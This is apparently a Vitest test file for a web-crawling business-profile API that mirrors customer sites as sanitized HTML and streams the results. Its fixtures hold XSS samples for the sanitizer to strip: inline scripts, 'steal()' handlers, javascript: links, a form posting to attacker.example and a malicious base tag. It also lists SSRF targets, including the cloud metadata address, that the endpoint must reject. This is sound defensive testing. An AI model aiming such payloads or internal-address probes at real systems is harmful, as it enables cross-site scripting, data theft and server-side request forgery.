import { createApp } from '@api/app';
import { config } from '@api/core/config';
import { llmGateway } from '@api/core/llm';
import { resetAuthRepository } from '@api/modules/auth';
import {
  AuthSessionResponseSchema,
  CrawlMirrorResponseSchema,
  CrawlPreviewPageSchema,
  type CrawlStreamEvent,
  CrawlStreamEventSchema,
} from '@app/shared';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { resetBusinessProfileRepository } from './business-profile.repository';
import {
  buildBriefFallbackPreview,
  buildSanitizedDomMirror,
  extractCrawlPreview,
  extractStylesheetHrefs,
} from './crawl-preview';
import {
  assertCrawlMirrorQuota,
  assertDeepSearchQuota,
  buildCrawlMirrorPage,
  CRAWL_MIRROR_MAX_PER_HOUR,
  type FetchLike,
  resetCrawlMirrorQuotaForTests,
  resetDeepSearchQuotaForTests,
  setCrawlMirrorFetchForTests,
} from './deep-search';

const fixtures = vi.hoisted(() => ({ fetch: undefined as FetchLike | undefined }));
vi.mock('./deep-search', async (importOriginal) => {
  const original = await importOriginal<typeof import('./deep-search')>();
  return {
    ...original,
    runAgenticCompanyDeepSearch: (
      input: Parameters<typeof original.runAgenticCompanyDeepSearch>[0],
      options?: Parameters<typeof original.runAgenticCompanyDeepSearch>[1],
    ) => original.runAgenticCompanyDeepSearch(input, { ...options, fetchImpl: fixtures.fetch }),
  };
});

const SITE = 'https://sever.example/';
const HTML = `<!doctype html><html><head>
  <title>Север &amp; Склад</title>
  <script type="application/ld+json">
    {"@type":"Organization","name":"ООО Север","industry":"Складская логистика","numberOfEmployees":{"value":52}}
  </script>
  </head><body><nav><a href=/about>О компании</a><a href="/services">Услуги</a></nav>
  <h1>Складская логистика</h1><p>Работаем с <strong>Битрикс24</strong> и 1С.</p>
  <section id="services"><h2>Услуги</h2><h3>Ответственное хранение</h3></section>
  <footer><a href="mailto:info@sever.example">Почта</a><a href="/contacts">Связаться</a></footer>
  </body></html>`;

describe('crawl preview extraction', () => {
  it('returns actual headings, links, and grounded facts with stable block IDs', () => {
    const { page, evidence } = extractCrawlPreview(HTML, new URL(SITE));
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({
      title: 'Север & Склад',
      url: SITE,
      path: '/',
      host: 'sever.example',
      status: 'ok',
    });
    expect(page.blocks).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ kind: 'nav', text: 'О компании', href: `${SITE}about` }),
        expect.objectContaining({ kind: 'hero', text: 'Складская логистика' }),
        expect.objectContaining({ kind: 'paragraph', text: 'Работаем с Битрикс24 и 1С.' }),
        expect.objectContaining({ kind: 'service', text: 'Ответственное хранение' }),
        expect.objectContaining({ kind: 'link', href: `${SITE}contacts`, label: 'Подвал' }),
      ]),
    );
    expect(new Set(evidence.map(({ fieldKey }) => fieldKey))).toEqual(
      new Set(['company', 'industry', 'services', 'software', 'scale', 'contacts']),
    );
    for (const fact of evidence) {
      expect(page.blocks.find(({ id }) => id === fact.blockId)).toMatchObject({
        text: fact.value,
        fieldKey: fact.fieldKey,
      });
    }
    expect(extractCrawlPreview(HTML, new URL(SITE)).page.blocks).toEqual(page.blocks);
    const oversized = extractCrawlPreview(
      '<p>' +
        'а'.repeat(600) +
        '</p>' +
        Array.from({ length: 100 }, (_, i) => `<p>Строка ${i}</p>`).join(''),
      new URL(SITE),
    );
    expect(oversized.page.blocks).toHaveLength(24);
    expect(oversized.page.blocks[0]?.text).toHaveLength(240);
  });

  it('suppresses active and hidden markup and only exposes HTTP(S) link data', () => {
    const html = `<script><h1>Script marker</h1></script><style>Style marker</style>
      <template><p>Hidden template</p></template><div hidden><h2>Hidden div</h2></div>
      <iframe src="https://elsewhere.example"><h1>Iframe marker</h1></iframe>
      <svg><a href="/svg">SVG marker</a></svg>
      <h1 onclick="handler()">Real &lt;em&gt; text &#x110000;</h1>
      <a href="java&#x09;script:alert(1)">Script link</a><a href="data:text/html,bad">Data link</a>
      <a href="https://guest:secret@other.example/">Credentials</a>
      <a href="/safe?one=1&amp;two=2" onclick="handler()">Useful link</a>
      <script type="application/ld+json">{"@type":{"toString":0}}</script>`;
    const snapshot = extractCrawlPreview(html, new URL(SITE));
    expect(snapshot.page.blocks.map(({ text }) => text)).toEqual([
      'Real <em> text �',
      'Useful link',
    ]);
    expect(snapshot.page.blocks.flatMap(({ href }) => (href ? [href] : []))).toEqual([
      `${SITE}safe?one=1&two=2`,
    ]);
    expect(snapshot.evidence).toEqual([]);
  });

  it('recognizes bot challenges and preserves the customer’s real brief', () => {
    expect(
      extractCrawlPreview(
        '<title>Just a moment...</title><h1>Verify you are human</h1>',
        new URL(SITE),
      ).page.status,
    ).toBe('blocked');
    const page = buildBriefFallbackPreview(
      {
        problem: 'Долго согласуем поставки',
        businessHint: 'Оптовый склад',
        document: { filename: 'Поставки.pdf', excerpt: 'Три этапа проверки' },
      },
      new URL(SITE),
    );
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({
      protocol: 'brief',
      status: 'fallback',
      host: 'sever.example',
    });
    expect(page.blocks.map(({ text }) => text)).toEqual([
      'Ваш запрос',
      'Долго согласуем поставки',
      'Оптовый склад',
      'Поставки.pdf',
      'Три этапа проверки',
    ]);
  });
});

const API = '/api/v1/business-profile/me/enrich/stream';
const MIRROR_API = '/api/v1/business-profile/me/crawl-mirror';

describe('sanitized DOM mirror', () => {
  const MIRROR_SITE = 'https://sever.example/about';
  const MIRROR_HTML = `<!doctype html><html><head>
    <base href="https://attacker.example/">
    <title>Север &amp; Склад</title>
    <meta http-equiv="Content-Security-Policy" content="default-src 'none'">
    <meta name="description" content="Складская логистика для бизнеса">
    <link rel="stylesheet" href="/assets/site.css">
    </head><body>
    <script>window.alert('script marker')</script>
    <noscript><img src="https://tracker.example/pixel.gif"></noscript>
    <iframe src="https://attacker.example/frame"></iframe>
    <h1 onclick="steal()">Складская логистика</h1>
    <p>Работаем с <strong>Битрикс24</strong> и 1С, доставляем по всей России.</p>
    <img src="/logo.png" srcset="/logo.png 1x, /logo@2x.png 2x" onerror="steal()">
    <a href="/services" onclick="steal()">Услуги</a>
    <a href="java&#x09;script:alert(1)">Плохая ссылка</a>
    <a href="data:text/html,<script>alert(1)</script>">Data ссылка</a>
    <form action="https://attacker.example/collect" method="post"><input name="q"></form>
    <style>.hero{background:url(../img/hero.png)}</style>
    </body></html>`;

  it('strips active content, handlers, CSP meta, frames and author base tags', () => {
    const { sanitizedHtml, renderMode } = buildSanitizedDomMirror(MIRROR_HTML, MIRROR_SITE);
    expect(renderMode).toBe('live_dom');
    expect(sanitizedHtml).not.toMatch(/<script/i);
    expect(sanitizedHtml).not.toMatch(/<iframe|<noscript|<object|<embed/i);
    expect(sanitizedHtml).not.toContain('script marker');
    expect(sanitizedHtml).not.toContain('tracker.example');
    expect(sanitizedHtml).not.toMatch(/\son[a-z]+\s*=/i);
    expect(sanitizedHtml).not.toContain('javascript:');
    expect(sanitizedHtml).not.toContain('attacker.example/collect');
    expect(sanitizedHtml).not.toContain('Content-Security-Policy');
    expect(sanitizedHtml).not.toContain('<base href="https://attacker.example/');
    expect(sanitizedHtml).toContain('<base href="https://sever.example/about">');
    expect(sanitizedHtml).toContain('<h1>Складская логистика</h1>');
    expect(sanitizedHtml).toContain('Плохая ссылка');
    expect(sanitizedHtml).toContain('<form>');
  });

  it('absolutizes relative assets and inline CSS against the page URL', () => {
    const { sanitizedHtml } = buildSanitizedDomMirror(MIRROR_HTML, MIRROR_SITE);
    expect(sanitizedHtml).toContain('<img src="https://sever.example/logo.png"');
    expect(sanitizedHtml).toContain(
      'srcset="https://sever.example/logo.png 1x, https://sever.example/logo@2x.png 2x"',
    );
    expect(sanitizedHtml).toContain('<a href="https://sever.example/services"');
    expect(sanitizedHtml).toContain('url(https://sever.example/img/hero.png)');
    expect(sanitizedHtml).toContain('<style data-mirror-helper>');
  });

  it('inlines external stylesheets and rewrites their relative url() against the CSS URL', async () => {
    const pageUrl = new URL('https://crawl.example/services');
    const html = `<!doctype html><html><head><title>Сервисный центр</title>
      <link rel="stylesheet" href="/assets/site.css">
      <link rel="stylesheet" href="https://cdn.crawl.example/theme.css"></head>
      <body><h1>Сервисный центр</h1><p>Ремонтируем оборудование и поставляем запчасти.</p>
      <a href="/about">О компании</a></body></html>`;
    const requested: string[] = [];
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      if (href === 'https://crawl.example/assets/site.css') {
        return new Response(
          '@import url("https://attacker.example/x.css");.hero{background:url(../fonts/a.woff2)}',
          { headers: { 'content-type': 'text/css' } },
        );
      }
      if (href === 'https://cdn.crawl.example/theme.css') {
        return new Response('.mark{background:url(/img/mark.svg)}', {
          headers: { 'content-type': 'text/css' },
        });
      }
      return new Response('', { status: 404 });
    };

    const { page, evidence } = await buildCrawlMirrorPage(
      { url: pageUrl, html },
      fetchImpl,
      AbortSignal.timeout(5_000),
    );

    expect(extractStylesheetHrefs(html, pageUrl)).toEqual([
      'https://crawl.example/assets/site.css',
      'https://cdn.crawl.example/theme.css',
    ]);
    expect(requested).toEqual([
      'https://crawl.example/assets/site.css',
      'https://cdn.crawl.example/theme.css',
    ]);
    expect(page.renderMode).toBe('live_dom');
    expect(page.sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(page.sanitizedHtml).toContain('url(https://crawl.example/fonts/a.woff2)');
    expect(page.sanitizedHtml).toContain('url(https://cdn.crawl.example/img/mark.svg)');
    expect(page.sanitizedHtml).not.toContain('@import');
    expect(page.sanitizedHtml).not.toContain('attacker.example');
    expect(page.sanitizedHtml).toContain('<a href="https://crawl.example/about"');
    expect(Array.isArray(evidence)).toBe(true);
    expect(CrawlPreviewPageSchema.parse(page).sanitizedHtml).toBe(page.sanitizedHtml);
  });

  it('keeps absolute stylesheet links when a stylesheet cannot be fetched', async () => {
    const html = `<!doctype html><html><head><title>Магазин</title>
      <link rel="stylesheet" href="/missing.css"></head>
      <body><h1>Магазин стройматериалов</h1><p>Продаём кирпич, цемент и инструменты оптом.</p></body></html>`;
    const { page } = await buildCrawlMirrorPage(
      { url: new URL('https://shop.example/'), html },
      async () => new Response('', { status: 502 }),
      AbortSignal.timeout(5_000),
    );
    expect(page.sanitizedHtml).toContain(
      '<link rel="stylesheet" href="https://shop.example/missing.css">',
    );
  });

  it('synthesizes an inspectable semantic DOM from metadata for empty CSR pages', () => {
    const spa = `<!doctype html><html><head>
      <title>Север — склад и доставка</title>
      <meta name="description" content="Ответственное хранение, комплектация и доставка по России">
      <script type="application/ld+json">{"@type":"Organization","name":"ООО Север","telephone":"+7 495 000-00-00"}</script>
      </head><body><div id="root"></div><script src="/app.js"></script></body></html>`;
    const { sanitizedHtml, renderMode } = buildSanitizedDomMirror(spa, SITE);
    expect(renderMode).toBe('synthesized_dom');
    expect(sanitizedHtml).toContain('<main data-mirror-synthesized>');
    expect(sanitizedHtml).toContain('<h1>Север — склад и доставка</h1>');
    expect(sanitizedHtml).toContain(
      '<p>Ответственное хранение, комплектация и доставка по России</p>',
    );
    expect(sanitizedHtml).toContain('<table>');
    expect(sanitizedHtml).toContain('ООО Север');
    expect(sanitizedHtml).toContain('<a href="https://sever.example/"');
    expect(sanitizedHtml).not.toMatch(/<script|<div id="root"/i);
  });

  it('produces a readable brief DOM so the iframe renders the customer document', () => {
    const page = buildBriefFallbackPreview(
      {
        problem: 'Долго согласуем поставки',
        businessHint: 'Оптовый склад',
        document: { filename: 'Поставки.pdf', excerpt: 'Три этапа проверки' },
      },
      new URL(SITE),
    );
    expect(page.renderMode).toBe('brief_dom');
    expect(page.sanitizedHtml).toContain('<h1>Ваш запрос</h1>');
    expect(page.sanitizedHtml).toContain('Долго согласуем поставки');
    expect(page.sanitizedHtml).toContain('Три этапа проверки');
    expect(CrawlPreviewPageSchema.parse(page).renderMode).toBe('brief_dom');
  });
});

function post(app: ReturnType<typeof createApp>, path: string, input: unknown, token?: string) {
  return app.request(path, {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      ...(token ? { authorization: `Bearer ${token}` } : {}),
    },
    body: JSON.stringify(input),
  });
}

async function customer(app: ReturnType<typeof createApp>) {
  const res = await post(app, '/api/v1/auth/register/customer', {
    email: 'preview@example.com',
    password: 'CustomerPass2026!',
    fullName: 'Тестовый заказчик',
    companyName: 'Компания Север',
  });
  expect(res.status).toBe(201);
  const session = AuthSessionResponseSchema.parse(await res.json());
  const profile = await post(
    app,
    '/api/v1/business-profile/onboarding/complete',
    {
      customerTrack: 'knows_problem',
    },
    session.token,
  );
  expect(profile.status).toBe(200);
  return session;
}

function eventsFrom(text: string): CrawlStreamEvent[] {
  return text
    .split('\n')
    .filter((line) => line.startsWith('data: '))
    .map((line) => CrawlStreamEventSchema.parse(JSON.parse(line.slice(6))));
}

describe('business profile SSE', () => {
  const app = createApp();
  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  it('checks authentication, unsafe URLs, and the existing quota before opening SSE', async () => {
    expect((await post(app, API, { website: SITE })).status).toBe(401);
    const session = await customer(app);
    expect((await post(app, API, { website: 'http://127.0.0.1' }, session.token)).status).toBe(400);
    for (let i = 0; i < config.DEEP_SEARCH_MAX_PER_HOUR; i++)
      assertDeepSearchQuota(session.user.id);
    expect((await post(app, API, { website: SITE }, session.token)).status).toBe(429);
  });

  it('emits framed site data and evidence before synthesis resolves, then persists the workspace', async () => {
    fixtures.fetch = async (url) =>
      String(url) === SITE
        ? new Response(HTML, {
            headers: {
              'content-type': 'text/html',
              'x-frame-options': 'DENY',
              'content-security-policy': "frame-ancestors 'none'",
            },
          })
        : new Response('', { status: 404 });
    const session = await customer(app);
    const ready = Promise.withResolvers<Awaited<ReturnType<typeof llmGateway.complete>>>();
    const synthesis = vi.spyOn(llmGateway, 'complete').mockImplementationOnce(() => ready.promise);
    const res = await post(app, API, { website: SITE }, session.token);
    expect(res.headers.get('content-type')).toBe('text/event-stream');
    const reader = res.body?.getReader();
    if (!reader) throw new Error('Missing SSE body');
    const decoder = new TextDecoder();
    let body = '';
    try {
      while (!body.includes('event: evidence')) {
        const chunk = await reader.read();
        if (chunk.done) throw new Error('SSE closed before evidence');
        body += decoder.decode(chunk.value, { stream: true });
      }
      expect(eventsFrom(body).map(({ type }) => type)).toEqual([
        'status',
        'status',
        'page',
        'evidence',
      ]);
      expect(body).toContain('Складская логистика');
      const pageEvent = eventsFrom(body).find((event) => event.type === 'page');
      if (pageEvent?.type !== 'page') throw new Error('Missing page event');
      expect(pageEvent.page.renderMode).toBe('live_dom');
      expect(pageEvent.page.sanitizedHtml).toContain('<h1>Складская логистика</h1>');
      expect(pageEvent.page.sanitizedHtml).toContain('<base href="https://sever.example/">');
      expect(pageEvent.page.sanitizedHtml).toContain(
        '<a href="https://sever.example/about" rel="noreferrer noopener">О компании</a>',
      );
      expect(pageEvent.page.sanitizedHtml).not.toMatch(/<script|<iframe/i);
      expect(body).not.toContain('profile_ready');
      await vi.waitFor(() => expect(synthesis).toHaveBeenCalledOnce());
      ready.resolve({ content: '{}', model: 'test', provider: 'mock' });

      while (true) {
        const chunk = await reader.read();
        if (chunk.done) break;
        body += decoder.decode(chunk.value, { stream: true });
      }
      const events = eventsFrom(body);
      expect(events.filter(({ type }) => type === 'evidence')).toHaveLength(6);
      expect(events.at(-2)).toMatchObject({
        type: 'profile_ready',
        workspace: { profile: { website: SITE, lastDeepSearch: { websitePagesRead: 1 } } },
      });
      expect(events.at(-1)).toEqual({ type: 'done' });
    } finally {
      ready.resolve({ content: '{}', model: 'test', provider: 'mock' });
      await reader.cancel();
    }
  });

  it('falls back to the real brief when a site returns a block or no URL was supplied', async () => {
    const upstream = vi.fn<FetchLike>(async () => new Response('', { status: 403 }));
    fixtures.fetch = upstream;
    const { token } = await customer(app);
    const brief = {
      problem: 'Распределить заказы по складам',
      businessHint: 'Три филиала',
      document: { filename: 'Логистика.pdf', excerpt: 'Проверять остатки каждый час' },
    };
    const body = await (await post(app, API, { website: SITE, brief }, token)).text();
    expect(eventsFrom(body).map(({ type }) => type)).toEqual([
      'status',
      'fallback',
      'status',
      'profile_ready',
      'done',
    ]);
    expect(eventsFrom(body)[1]).toMatchObject({
      type: 'fallback',
      reason: 'blocked',
      page: { protocol: 'brief' },
    });
    const fallbackPage = eventsFrom(body)[1];
    if (fallbackPage?.type !== 'fallback') throw new Error('Missing fallback event');
    expect(fallbackPage.page.renderMode).toBe('brief_dom');
    expect(fallbackPage.page.sanitizedHtml).toContain(brief.document.excerpt);
    expect(body).toContain(brief.document.excerpt);
    upstream.mockClear();
    const noSite = eventsFrom(await (await post(app, API, { website: '', brief }, token)).text());
    expect(noSite[1]).toMatchObject({ type: 'fallback', reason: 'no_website' });
    expect(upstream.mock.calls.some(([url]) => String(url) === SITE)).toBe(false);
  });

  it('stops the crawl when the SSE response is cancelled', async () => {
    const { token } = await customer(app);
    const started = Promise.withResolvers<void>();
    const cancelled = Promise.withResolvers<void>();
    fixtures.fetch = (_url, init) =>
      new Promise((_, reject) => {
        const signal = init?.signal;
        if (!signal) {
          reject(new Error('No crawl signal'));
          return;
        }
        started.resolve();
        signal.addEventListener(
          'abort',
          () => {
            cancelled.resolve();
            reject(signal.reason);
          },
          { once: true },
        );
      });
    const synthesis = vi.spyOn(llmGateway, 'complete');
    const response = await post(app, API, { website: SITE }, token);
    await started.promise;
    await response.body?.cancel();
    await cancelled.promise;
    expect(synthesis).not.toHaveBeenCalled();
    const profile = await app.request('/api/v1/business-profile/me', {
      headers: { authorization: `Bearer ${token}` },
    });
    expect(await profile.json()).toMatchObject({ profile: { website: null } });
  });

  it('delivers a safe terminal error if synthesis fails after progress', async () => {
    const { token } = await customer(app);
    vi.spyOn(llmGateway, 'complete').mockRejectedValueOnce(new Error('private upstream detail'));
    const response = await post(app, API, { website: '', descriptionHint: 'Доставка' }, token);
    const body = await response.text();
    expect(eventsFrom(body).at(-1)).toMatchObject({
      type: 'error',
      error: { code: 'CRAWL_FAILED' },
    });
    expect(body).not.toContain('private upstream detail');
    expect(body).not.toContain('profile_ready');
  });
});

describe('crawl mirror endpoint', () => {
  const app = createApp();
  const MIRROR_SITE = 'https://crawl.example/services';
  const MIRROR_HTML = `<!doctype html><html><head>
    <title>Сервисный центр «Север»</title>
    <meta http-equiv="Content-Security-Policy" content="default-src 'none'">
    <meta http-equiv="refresh" content="0;url=https://attacker.example/">
    <meta property="og:site_name" content="ООО Север Сервис">
    <script type="application/ld+json">{"@type":"Organization","name":"ООО Север Сервис","industry":"Сервис оборудования","telephone":"+7 495 000-00-00"}</script>
    <link rel="stylesheet" href="/site.css">
    </head><body>
    <script>window.alert('leak')</script>
    <iframe src="https://attacker.example/frame"></iframe>
    <h1>Сервисный центр «Север»</h1>
    <p>Ремонтируем промышленное оборудование и поставляем запчасти.</p>
    <a href="/about" onclick="steal()">О компании</a>
    <a href="javascript:alert(1)">Небезопасная ссылка</a>
    <img src="/logo.svg">
    </body></html>`;

  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  function mirrorFetch(): FetchLike {
    return async (url) => {
      const href = String(url);
      if (href === MIRROR_SITE) {
        return new Response(MIRROR_HTML, { headers: { 'content-type': 'text/html' } });
      }
      if (href === 'https://crawl.example/site.css') {
        return new Response('.mark{background:url(/img/mark.svg)}', {
          headers: { 'content-type': 'text/css' },
        });
      }
      return new Response('', { status: 404 });
    };
  }

  it('authenticates the caller and rejects private, loopback and metadata SSRF targets', async () => {
    expect((await post(app, MIRROR_API, { url: MIRROR_SITE })).status).toBe(401);
    const session = await customer(app);
    for (const url of [
      'http://127.0.0.1/',
      'http://127.0.0.1:5432/',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.5/',
      'http://192.168.1.10/',
      'http://localhost:3000/',
      'http://[::1]/',
      'http://redis/',
    ]) {
      expect((await post(app, MIRROR_API, { url }, session.token)).status).toBe(400);
    }
  });

  it('returns a sanitized HTML+CSS mirror of any real page', async () => {
    const session = await customer(app);
    fixtures.fetch = mirrorFetch();
    setCrawlMirrorFetchForTests(fixtures.fetch);

    const res = await post(app, MIRROR_API, { url: MIRROR_SITE }, session.token);
    expect(res.status).toBe(200);
    const body = CrawlMirrorResponseSchema.parse(await res.json());

    expect(body.page).toMatchObject({
      url: MIRROR_SITE,
      host: 'crawl.example',
      path: '/services',
      protocol: 'https',
      status: 'ok',
      renderMode: 'live_dom',
    });
    expect(body.page.sanitizedHtml).toContain('<h1>Сервисный центр «Север»</h1>');
    expect(body.page.sanitizedHtml).toContain('<base href="https://crawl.example/services">');
    expect(body.page.sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(body.page.sanitizedHtml).toContain('url(https://crawl.example/img/mark.svg)');
    expect(body.page.sanitizedHtml).toContain('<img src="https://crawl.example/logo.svg">');
    expect(body.page.sanitizedHtml).toContain(
      '<a href="https://crawl.example/about" rel="noreferrer noopener">О компании</a>',
    );
    expect(body.page.sanitizedHtml).not.toMatch(/<script|<iframe|<meta http-equiv/i);
    expect(body.page.sanitizedHtml).not.toContain('javascript:');
    expect(body.page.sanitizedHtml).not.toContain('attacker.example');
    expect(body.evidence.some((item) => item.fieldKey === 'company')).toBe(true);
  });

  it('reports an unavailable upstream page and enforces the mirror rate limit', async () => {
    const session = await customer(app);
    setCrawlMirrorFetchForTests(async () => new Response('', { status: 503 }));
    expect(
      (await post(app, MIRROR_API, { url: 'https://down.example/' }, session.token)).status,
    ).toBe(502);

    resetCrawlMirrorQuotaForTests();
    for (let i = 0; i < CRAWL_MIRROR_MAX_PER_HOUR; i++) {
      assertCrawlMirrorQuota(session.user.id);
    }
    expect((await post(app, MIRROR_API, { url: MIRROR_SITE }, session.token)).status).toBe(429);
  });
});
